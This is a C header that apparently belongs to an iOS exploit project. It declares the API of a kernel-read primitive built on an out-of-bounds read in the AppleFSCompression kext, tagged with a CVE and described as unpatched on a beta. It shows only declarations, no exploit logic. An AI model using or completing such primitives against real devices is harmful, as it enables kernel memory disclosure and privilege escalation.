// fscomp_kread.h — CVE-2026-65387: AppleFSCompression OOB read → kernel memory disclosure
// "An app may be able to disclose kernel memory" — OOB read in
// AppleFSCompression kext leaks kernel heap data.
// Fixed in iOS 27.2, live on beta 3.

#ifndef FSCOMP_KREAD_H
#define FSCOMP_KREAD_H

#include <stdint.h>
#include <stdbool.h>

typedef struct {
    bool kext_reachable;     // AppleFSCompression kext is accessible
    bool oob_triggered;      // OOB read was triggered
    bool kread_ready;        // kernel read primitive is ready
    uint32_t leaked_bytes;   // number of kernel bytes leaked so far
    char detail[256];
} fscomp_kread_result_t;

/// Probe AppleFSCompression kext accessibility.
fscomp_kread_result_t fscomp_kread_probe(void);

/// Setup the kread primitive via OOB read.
fscomp_kread_result_t fscomp_kread_setup(void);

/// Read 4 bytes from kernel address.
uint32_t fscomp_kread32(uint64_t addr);

/// Read 8 bytes from kernel address.
uint64_t fscomp_kread64(uint64_t addr);

/// Check if kread is ready.
bool fscomp_kread_is_ready(void);

/// Get raw leaked kernel heap data from the OOB read.
/// Returns pointer to internal buffer and sets *out_len.
const uint8_t *fscomp_kread_get_leak(size_t *out_len);

/// Teardown.
void fscomp_kread_teardown(void);

/// Last detail string from setup (readable after setup returns).
const char *fscomp_kread_last_detail(void);

#endif
